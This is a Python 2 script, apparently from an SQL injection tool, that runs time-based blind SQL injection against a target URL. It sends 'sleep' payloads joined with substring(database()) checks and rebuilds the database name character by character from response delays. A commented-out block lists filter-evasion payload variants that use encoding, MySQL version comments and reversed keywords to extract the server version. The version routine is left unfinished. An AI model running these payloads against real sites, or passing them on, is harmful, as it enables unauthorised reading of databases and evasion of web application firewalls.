import os
import requests
import Common

def DatabasesInj(w):
	Common.Clear()
	Common.Logo()
	
	req = requests.get(w)

	CurrentList = Common.loweralphabetKeyboard
	CurrentList += Common.upperalphabetKeyboard
	CurrentList += Common.NumberKeyboard
	CurrentList += Common.UnderScoreKeyboard
	
	Average = 5 + int(req.elapsed.total_seconds())
	Payload = "/**/and/**/(select/**/sleep(" + str(Average) + "))"

	Limit = 1
	x = 0
	Database = ""
	Databases = []
	bVal_Getting = True

	req = requests.get(w + Payload)

	if int(req.elapsed.total_seconds()) >= Average:
		while bVal_Getting:
			if x == len(CurrentList):
				print Database
				if Database == "":
					print "False Postive"
					bVal_Getting = False
				else:
					return
			elif Database == "000":
				print "False Postive"
				bVal_Getting = False
			
			Payload = "/**/and/**/(select/**/sleep(" + str(Average) + "))/**/and/**/(substring(database()," + str(Limit) + ",1)='"+CurrentList[x]+"')=1"
			req = requests.get(w + Payload)
			if int(req.elapsed.total_seconds()) >= Average:
				Database += CurrentList[x]
				print str(int(req.elapsed.total_seconds())) + "|" + str(Average) + "|" + Database
				Limit += 1
				x = 0
			x += 1
			

	

	


	Limit = 1
	x = 0
	Version = ""
	bVal_Getting = True















'''
	print "%%41Nd/**/(%%53El%%45cT%20" + sleepTxt + ")/**/A%%4ed/**/(%%53uB%%53tRi%%4eg(%%56Er%%53iOn()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "and(select " + sleepTxt + ")and(substring(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "+and+(select+" + sleepTxt + ")+and+(substring(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**//*50000and*//**/(/*50000select*/ " + sleepTxt + ")/**//*50000and*//**/(/*50000substring*/(/*50000version()*/," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/a/**/nd/**/(se/**/lect " + sleepTxt + ")/**/a/**/nd/**/(subs/**/tring(ve/**/rsion()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/REVERSE(dna)/**/(REVERSE(tceles) " + sleepTxt + ")/**/REVERSE(dna)/**/(REVERSE(gnirtsbus)(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
'''